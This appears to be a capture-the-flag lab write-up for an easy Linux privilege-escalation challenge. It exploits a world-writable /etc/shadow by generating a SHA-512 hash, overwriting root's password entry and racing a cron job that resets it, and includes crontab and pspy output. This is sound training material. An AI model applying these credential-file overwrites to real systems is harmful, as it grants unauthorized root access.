* **Difficulty**: Easy
* **Categories**: Weak File Permissions
* **Description**: The /etc/shadow file is world-writable, allowing the user to overwrite the root password hash. However, a cron job resets the root password every minute, adding a race condition.
* **Author**: malwaredetective

Upon logging in, you’re greeted by a taunting MOTD warning you not to mess with the admin’s password!

```
******************************************************
*            !!! WARNING FROM THE ADMIN !!!          *
*                                                    *
*   To all you pathetic low-privilege users:         *
*   STOP changing my password!                       *
*                                                    *
*   I’ve upgraded my defenses, so your feeble        *
*   attempts accomplish NOTHING in the end.          *
*                                                    *
*   I won't reveal my secret weapon, but             *
*   unless you're quicker than a caffeinated         *
*   squirrel, give up now!                           *
*                                                    *
*   If you thought you could outsmart me,            *
*   think again!                                     *
******************************************************
```

When enumerating the host, we identify that a cron job executes `/root/reset-password.sh` once a minute. We don't have permission to read the contents of the script, but can assume that it will reset the root users credentials.

```bash
hacker@root-crawler-level-3:~$ cat /etc/crontab
# /etc/crontab: system-wide crontab
# Unlike any other crontab you don't have to run the `crontab'
# command to install the new version when you edit this file
# and files in /etc/cron.d. These files also have username fields,
# that none of the other crontabs do.

SHELL=/bin/sh
# You can also override PATH, but by default, newer versions inherit it from the environment
#PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin

# Example of job definition:
# .---------------- minute (0 - 59)
# |  .------------- hour (0 - 23)
# |  |  .---------- day of month (1 - 31)
# |  |  |  .------- month (1 - 12) OR jan,feb,mar,apr ...
# |  |  |  |  .---- day of week (0 - 6) (Sunday=0 or 7) OR sun,mon,tue,wed,thu,fri,sat
# |  |  |  |  |
# *  *  *  *  * user-name command to be executed
17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
25 6    * * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }
47 6    * * 7   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.weekly; }
52 6    1 * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.monthly; }
#
* * * * * root /root/reset-password.sh
```

Checking the permissions of `/etc/shadow`, we discover that it's running a vulnerable configuration and is world-writable. We should be able to exploit this configuration by resetting the root users password.

```bash
hacker@root-crawler-level-3:~$ ls -la /etc/shadow
-rw-rw-rw- 1 root shadow 912 Jun 21 20:08 /etc/shadow
```

First we need to generate our password hash using: `mkpasswd -m sha-512 [password]`:

```bash
hacker@root-crawler-level-3:~$ mkpasswd -m sha-512 newrootpassword
$6$ZgdNkUYm1dy9Mgym$l79ERlfcmTKPEnLnA.3ZbMpHMRdXTLwp2JSQdj1YSpIi2ql06C1RKnuCCS0tZ2GPQWa6chll6ki7xwCUAQYlX.
```

The most simple solution is to open up `/etc/shadow` a text editor and replace the existing root password with our newly hashed credentials. Each section within `/etc/shadow` is separated by a `:` and denotes the following: `username:password:lastchg:min:max:warn:inactive:expire:reserved`. 

```bash
hacker@root-crawler-level-3:~$ cat /etc/shadow | grep root
root:$6$ZgdNkUYm1dy9Mgym$l79ERlfcmTKPEnLnA.3ZbMpHMRdXTLwp2JSQdj1YSpIi2ql06C1RKnuCCS0tZ2GPQWa6chll6ki7xwCUAQYlX.:20260:0:99999:7:::
```

After resetting the root users credentials, quickly try pivoting to root using `su root`. If you're too slow, then you may receive an authentication error similar to below.

```bash
hacker@root-crawler-level-3:~$ su root
Password:
su: Authentication failure
```

Successfully modifying the root users password and surviving the race condition against the cron job will result in a root shell. 

```
hacker@root-crawler-level-3:~$ su root
Password:
root@root-crawler-level-3:/home/hacker# id
uid=0(root) gid=0(root) groups=0(root)
```

With a root shell, we can now examine the contents of `/root/reset-password.sh`. As expected, it was resetting the root users password.

```bash
root@root-crawler-level-3:~# cat reset-password.sh
#!/bin/bash
echo 'root:M3jQsRhTo4CjDlZWgoBYJNe1S' | /usr/sbin/chpasswd
```

Although not necessary to solve this challenge, another option for discovering the cron job was to use PsSpy from `/opt/tools/psspy`. If you're really struggling with the race condition, try using `tmux` to open up PsSpy in one window and modify `/etc/shadow` within another immediately after the cron job executes.  

```bash
hacker@root-crawler-level-3:/opt/tools$ ./pspy64
pspy - version: v1.2.1 - Commit SHA: f9e6a1590a4312b9faa093d8dc84e19567977a6d


     ██▓███    ██████  ██▓███ ▓██   ██▓
    ▓██░  ██▒▒██    ▒ ▓██░  ██▒▒██  ██▒
    ▓██░ ██▓▒░ ▓██▄   ▓██░ ██▓▒ ▒██ ██░
    ▒██▄█▓▒ ▒  ▒   ██▒▒██▄█▓▒ ▒ ░ ▐██▓░
    ▒██▒ ░  ░▒██████▒▒▒██▒ ░  ░ ░ ██▒▓░
    ▒▓▒░ ░  ░▒ ▒▓▒ ▒ ░▒▓▒░ ░  ░  ██▒▒▒
    ░▒ ░     ░ ░▒  ░ ░░▒ ░     ▓██ ░▒░
    ░░       ░  ░  ░  ░░       ▒ ▒ ░░
                   ░           ░ ░
                               ░ ░

Config: Printing events (colored=true): processes=true | file-system-events=false ||| Scanning for processes every 100ms and on inotify events ||| Watching directories: [/usr /tmp /etc /home /var /opt] (recursive) | [] (non-recursive)
Draining file system events due to startup...
done
2025/06/21 20:29:07 CMD: UID=1001  PID=231    | ./pspy64
2025/06/21 20:29:07 CMD: UID=1001  PID=28     | -bash
2025/06/21 20:29:07 CMD: UID=1001  PID=27     | sshd: hacker@pts/1
2025/06/21 20:29:07 CMD: UID=0     PID=16     | sshd: hacker [priv]
2025/06/21 20:29:07 CMD: UID=0     PID=15     | sshd: /usr/sbin/sshd -D [listener] 0 of 10-100 startups
2025/06/21 20:29:07 CMD: UID=0     PID=14     | /usr/sbin/cron -P
2025/06/21 20:29:07 CMD: UID=0     PID=1      | /bin/sh -c service cron start && /usr/sbin/sshd -D
2025/06/21 20:30:08 CMD: UID=0     PID=242    | /usr/sbin/CRON -P
2025/06/21 20:30:08 CMD: UID=0     PID=243    | /usr/sbin/CRON -P
2025/06/21 20:30:08 CMD: UID=0     PID=244    | /bin/bash /root/reset-password.sh
```
